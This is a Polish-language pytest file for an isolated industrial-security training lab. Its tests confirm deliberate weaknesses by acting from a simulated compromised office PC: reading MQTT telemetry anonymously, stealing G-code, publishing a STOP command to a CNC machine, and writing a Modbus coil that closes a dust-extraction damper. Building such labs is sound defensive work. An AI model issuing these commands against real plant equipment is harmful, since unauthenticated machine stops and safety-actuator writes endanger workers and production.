"""Lab v0: testy, które POTWIERDZAJĄ celowe słabości sieci niebezpiecznej.

Każdy test opisuje jedną podatność z lab/README.md („Celowe słabości v0”) i przechodzi wtedy,
gdy podatność istnieje. W v1 te same scenariusze dostaną testy odwrotne (połączenie odrzucone).
Atakujący to `biuro-pc`, przejęty komputer biurowy w tej samej sieci co hala.

Uruchomienie: make v0-up-atak, potem make test-v0.
"""

import json

import pytest

from pomocnicze.lab import Lab, czekaj_az, modbus

pytestmark = pytest.mark.security


def test_lab_nie_ma_wyjscia_do_internetu(v0: Lab) -> None:
    """Bezpieczeństwo samego labu: atakujący nie wychodzi poza sieci Dockera.

    Kod `curl`: 6 (nie rozwiązano nazwy), 7 (brak połączenia) albo 28 (limit czasu); inny błąd (np. brak `curl`)
    nie dowodzi izolacji.
    """
    wynik = v0.exec("biuro-pc", "curl", "-s", "-m", "5", "-o", "/dev/null", "https://example.com")
    assert wynik.returncode in {6, 7, 28}, wynik.stderr


def test_telemetria_dochodzi_do_chmury_przez_nat(v0: Lab) -> None:
    """Funkcjonalnie: maszyny łączą się z brokerem w chmurze przez router (NAT na 203.0.113.2)."""
    assert "New client connected from 203.0.113.2" in v0.logi("chmura-mqtt")


def test_podatnosc_anonimowy_odczyt_mqtt(v0: Lab) -> None:
    """Słabości 2 i 3: z biura bez hasła czytamy telemetrię wrzecion z brokera w chmurze."""
    wynik = v0.exec(
        "biuro-pc",
        "mosquitto_sub",
        "-h",
        "mqtt.chmura.example",
        "-t",
        "wood-tech/hala1/+/telemetria",
        "-C",
        "1",
        "-W",
        "10",
    )
    assert wynik.returncode == 0, wynik.stderr
    telemetria = json.loads(wynik.stdout)
    assert {"prad_A", "obroty_rpm", "sha256"} <= telemetria.keys()


def test_podatnosc_kradziez_projektu_z_serwera(v0: Lab) -> None:
    """Słabość 1 i 4: biuro pobiera G-code (własność intelektualna) z serwera projektów bez logowania."""
    wynik = v0.exec("biuro-pc", "curl", "-sf", "-m", "5", "http://serwer/projekty/blat-stolu.nc")
    assert wynik.returncode == 0
    assert "M3 S18000" in wynik.stdout


def test_podatnosc_api_cnc_dostepne_z_biura(v0: Lab) -> None:
    """Słabość 1 i 4: interfejs CNC przyjmujący programy jest osiągalny z biura bez uwierzytelnienia."""
    wynik = v0.exec("biuro-pc", "curl", "-sf", "-m", "5", "http://cnc-1:8080/status")
    assert wynik.returncode == 0
    assert json.loads(wynik.stdout)["cnc"] == "cnc-1"


def test_podatnosc_modbus_plc_dostepny_z_biura(v0: Lab) -> None:
    """Słabość 1 i 5: z biura czytamy rejestry PLC odpylania przez Modbus TCP (zapis działałby tak samo)."""
    wynik = modbus(v0, "biuro-pc", "plc-odpylanie", "czytaj_rejestry")
    assert wynik.returncode == 0, wynik.stdout + wynik.stderr
    assert len(json.loads(wynik.stdout)) == 3


def komendy(v0: Lab, cnc: str, komenda: str) -> int:
    """Ile razy obrabiarka zalogowała komendę MQTT (pole `komenda` ma tylko zdarzenie komenda_mqtt)."""
    return v0.logi(cnc).count(f'"komenda": "{komenda}"')


def test_podatnosc_wstrzykniecie_komendy_mqtt_z_biura(v0: Lab) -> None:
    """Słabość 3: biuro bez hasła publikuje STOP w temacie komend obrabiarki, a obrabiarka go wykonuje (T08)."""
    przed = komendy(v0, "cnc-2", "STOP")
    try:
        wynik = v0.exec(
            "biuro-pc",
            "mosquitto_pub",
            "-h",
            "mqtt.chmura.example",
            "-t",
            "wood-tech/hala1/cnc-2/komenda",
            "-m",
            "STOP",
        )
        assert wynik.returncode == 0, wynik.stderr
        czekaj_az(
            lambda: komendy(v0, "cnc-2", "STOP") > przed,
            limit=10,
            okres=0.5,
            opis="cnc-2 nie zalogowała komendy STOP z biura",
        )
    finally:
        # obrabiarka zostaje zatrzymana, dopóki ktoś nie wyśle START
        v0.exec(
            "biuro-pc",
            "mosquitto_pub",
            "-h",
            "mqtt.chmura.example",
            "-t",
            "wood-tech/hala1/cnc-2/komenda",
            "-m",
            "START",
        )


def test_podatnosc_zapis_cewki_plc_z_biura(v0: Lab) -> None:
    """Słabość 5: biuro bez uwierzytelnienia zamyka przepustnicę odpylania (cewka 1), potem ją otwiera (T08)."""
    try:
        zapis = modbus(v0, "biuro-pc", "plc-odpylanie", "zapisz_cewke", "1", "0")
        assert zapis.returncode == 0, zapis.stdout + zapis.stderr
        assert zapis.stdout.strip() == "OK"

        odczyt = modbus(v0, "biuro-pc", "plc-odpylanie", "czytaj_cewke", "1")
        assert odczyt.returncode == 0, odczyt.stdout + odczyt.stderr
        assert odczyt.stdout.strip() == "False"
    finally:
        modbus(v0, "biuro-pc", "plc-odpylanie", "zapisz_cewke", "1", "1")

    przywrocona = modbus(v0, "biuro-pc", "plc-odpylanie", "czytaj_cewke", "1")
    assert przywrocona.stdout.strip() == "True"
